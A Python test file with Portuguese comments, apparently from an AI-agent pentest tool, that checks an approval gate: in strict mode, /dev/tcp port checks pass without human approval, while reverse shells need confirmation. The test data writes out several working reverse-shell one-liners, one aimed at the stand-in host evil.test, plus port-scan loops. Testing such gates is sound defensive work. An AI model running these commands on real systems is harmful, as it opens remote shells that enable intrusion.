"""Gate de aprovacao: /dev/tcp so pede HITL para reverse shell REAL, nao port-check.

Bug visto ao vivo: 3 agentes de recon pausaram esperando aprovacao porque o gate
casava qualquer ``/dev/tcp/`` como "reverse shell"; mas ``echo > /dev/tcp/IP/porta``
e so checagem de porta no alvo in-scope - recon legitimo, nao deve travar o scan.
"""

from __future__ import annotations

from anubis.guard.approval import Decision, check, default_policy

# O gate de CONFIRM so vale no modo estrito (default e permissivo); aqui testamos a
# PRECISAO da regra /dev/tcp no modo estrito.
_STRICT = default_policy(strict=True)


def _confirms(cmd: str) -> bool:
    return check(cmd, _STRICT).decision is Decision.CONFIRM


def test_port_check_dev_tcp_nao_pede_aprovacao() -> None:
    assert not _confirms("for p in 22 80 443; do echo > /dev/tcp/10.129.247.123/$p; done")
    assert not _confirms("cat < /dev/tcp/10.129.247.123/80")
    assert not _confirms("exec 3<>/dev/tcp/10.129.247.123/80")
    assert not _confirms('bash -c "echo > /dev/tcp/10.129.247.123/22" 2>/dev/null')


def test_reverse_shell_real_pede_aprovacao() -> None:
    assert _confirms("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
    assert _confirms("sh -i >& /dev/tcp/evil.test/9001 0>&1")
    assert _confirms('bash -c "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"')
